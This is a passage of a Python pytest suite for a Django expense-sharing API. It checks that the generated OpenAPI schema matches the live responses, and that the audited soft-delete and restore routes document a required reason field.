        resp = authenticated_client.get(f"/api/expenses/{expense_id}/")
        assert resp.status_code == 200, resp.json()
        _assert_response_matches(schema, "/api/expenses/{id}/", "get", resp)

    def test_the_edit_response_is_the_composite_detail(
        self, authenticated_client, schema, payload
    ):
        created = authenticated_client.post("/api/expenses/", payload, format="json")
        expense_id = created.json()["expense"]["id"]
        resp = authenticated_client.put(
            f"/api/expenses/{expense_id}/",
            {**payload, "title": "Таверна у моря", "reason": "typo"},
            format="json",
        )
        assert resp.status_code == 200, resp.json()
        _assert_response_matches(schema, "/api/expenses/{id}/", "put", resp)

    def test_the_booking_actions_answer_the_same_documented_detail(
        self, authenticated_client, schema, trip, people, excursion
    ):
        """«Внести остаток» and «Вернули залог» return ``serialize_expense_result`` too — the same
        ten keys. They were documented as «an object», which is true and says nothing; now that a
        component describes the shape, the money-writing action can point at it and be checked."""
        created = book_catamaran(authenticated_client, trip, people, excursion)
        expense_id = created.json()["expense"]["id"]

        settled = authenticated_client.post(
            f"/api/expenses/{expense_id}/booking/settle/",
            {"amount": "90.00", "payer": people["tolya"].id},
            format="json",
        )
        assert settled.status_code == 200, settled.json()
        _assert_response_matches(
            schema, "/api/expenses/{id}/booking/settle/", "post", settled
        )

    def test_a_replayed_transfer_answers_a_documented_status(
        self, authenticated_client, schema, trip, people
    ):
        """The same defect as on the composite create, one route over: a deduped POST answers 200
        and the document listed 201 alone, so a strict client reads a successful replay as an
        unexpected status over the one endpoint that records «я тебе отдал»."""
        body = {
            "trip": trip.id,
            "from_payer": people["zhenya"].id,
            "to_payer": people["tolya"].id,
            "amount": "25.00",
            "date": str(TODAY),
        }
        first = authenticated_client.post(
            "/api/settlements/", body, format="json", HTTP_IDEMPOTENCY_KEY="s-1"
        )
        assert first.status_code == 201, first.json()
        replay = authenticated_client.post(
            "/api/settlements/", body, format="json", HTTP_IDEMPOTENCY_KEY="s-1"
        )
        assert replay.status_code == 200, replay.json()
        _assert_response_matches(schema, "/api/settlements/", "post", replay)

    def test_the_nested_breakdown_and_balances_are_described_not_a_free_object(self, schema):
        """The whole point of the card: the numbers must be nameable by a generated client."""
        detail = _deref(
            schema,
            schema["paths"]["/api/expenses/{id}/"]["get"]["responses"]["200"]["content"][
                "application/json"
            ]["schema"],
        )
        breakdown = _deref(schema, detail["properties"]["breakdown"])
        assert {"per_individual", "per_payer_balance", "food_component"} <= set(
            breakdown["properties"]
        )
        balances = _deref(schema, detail["properties"]["balances"])
        assert {"per_payer", "edges"} <= set(balances["properties"])


    def test_every_nested_block_of_a_booking_card_conforms_to_the_document(
        self, authenticated_client, schema, trip, people, housing
    ):
        """Top-level keys are the cheap half. The numbers live three levels down.

        A villa carries the richest shape the endpoint has: a booking with a refundable deposit,
        a breakdown with all three components, echoed input rows and the trip's balances. Every
        one of those objects is described by a component now, so every one of them can be — and
        here is — compared key-for-key against the live answer.
        """
        created = authenticated_client.post(
            "/api/expenses/", villa_payload(trip, people, housing), format="json"
        )
        assert created.status_code == 201, created.json()
        node = schema["paths"]["/api/expenses/"]["post"]["responses"]["201"]["content"][
            "application/json"
        ]["schema"]
        _assert_conforms(schema, node, created.json())
        # ... and the parts that make it worth doing are really populated.
        body = created.json()
        assert body["booking"]["deposit"]["amount"] == "200.00"
        assert body["balances"]["edges"], body["balances"]


class TestEveryAuditedDeleteDocumentsItsReason:
    """Soft-delete is the ONLY way to correct wrongly recorded money, and every one of these
    routes 400s (``REASON_REQUIRED``) without a non-blank ``reason`` in the request body — which
    the document did not mention anywhere, on any of them. A generated client's ``delete(id)``
    has no parameter to put it in. The two ``restore`` routes were worse than silent: they
    documented the ROW serializer as the request body."""

    @pytest.fixture(scope="class")
    def schema(self):
        from drf_spectacular.generators import SchemaGenerator

        return SchemaGenerator().get_schema(request=None, public=True)

    @pytest.mark.parametrize(
        "path",
        [
            "/api/expenses/{id}/",
            "/api/settlements/{id}/",
            "/api/receipts/{id}/",
            "/api/categories/{id}/",
            "/api/persons/{id}/",
            "/api/trips/{id}/",
        ],
    )
    def test_the_delete_documents_a_reason_body(self, schema, path):
        body = schema["paths"][path]["delete"].get("requestBody")
        assert body is not None, f"DELETE {path} documents no body at all"
        node = _deref(schema, body["content"]["application/json"]["schema"])
        assert "reason" in node["properties"], node

    def test_the_lift_is_narrow_enough_to_refuse_a_body_that_is_not_a_reason(self):
        """The schema class documents a DELETE body ONLY when it is an audit-reason body.

        Without that narrowing, the next DELETE added to one of these viewsets without an
        ``@extend_schema`` would inherit ``serializer_class`` and be documented as taking the whole
        ROW — the defect this round is repairing, re-introduced by a route that said nothing.
        """
        from apps.common.mixins import AuditedDeleteAutoSchema
        from apps.expenses.serializers import ExpenseReadSerializer

        inspector = AuditedDeleteAutoSchema()
        inspector.method = "DELETE"
        inspector.get_request_serializer = lambda: ExpenseReadSerializer()
        assert inspector._get_request_body() is None

    def test_the_expense_delete_also_documents_the_toast_undo_flag(self, schema):
        node = _deref(
            schema,
            schema["paths"]["/api/expenses/{id}/"]["delete"]["requestBody"]["content"][
                "application/json"
            ]["schema"],
        )
        assert "hide_from_feed" in node["properties"], node

    @pytest.mark.parametrize(
        "path", ["/api/expenses/{id}/restore/", "/api/settlements/{id}/restore/"]
    )
    def test_restore_asks_for_a_reason_not_for_the_whole_row(self, schema, path):
        assert _request_properties(schema, path, "post") == {"reason"}

    def test_the_documented_delete_body_is_the_one_the_server_actually_enforces(
        self, authenticated_client, schema, trip, people, plain
    ):
        """The document is only worth something if the field it names is the field that works."""
        created = authenticated_client.post(
            "/api/expenses/",
            {
                "trip": trip.id,
                "category": plain.id,
                "title": "Таверна",
                "date": str(TODAY),
                "total": "30.00",
                "participations": _shares(people),
                "alcohol": [],
                "payments": [{"payer": people["zhenya"].id, "amount": "30.00"}],
            },
            format="json",
        )
        expense_id = created.json()["expense"]["id"]
        required = sorted(
            _deref(
                schema,
                schema["paths"]["/api/expenses/{id}/"]["delete"]["requestBody"]["content"][
                    "application/json"
                ]["schema"],
            )["required"]
        )
        assert required == ["reason"], required
        blank = authenticated_client.delete(
            f"/api/expenses/{expense_id}/", {"reason": ""}, format="json"
        )
        assert blank.status_code == 400 and blank.json()["code"] == "REASON_REQUIRED"
        ok = authenticated_client.delete(
            f"/api/expenses/{expense_id}/", {"reason": "внесли дважды"}, format="json"
        )
        assert ok.status_code == 204
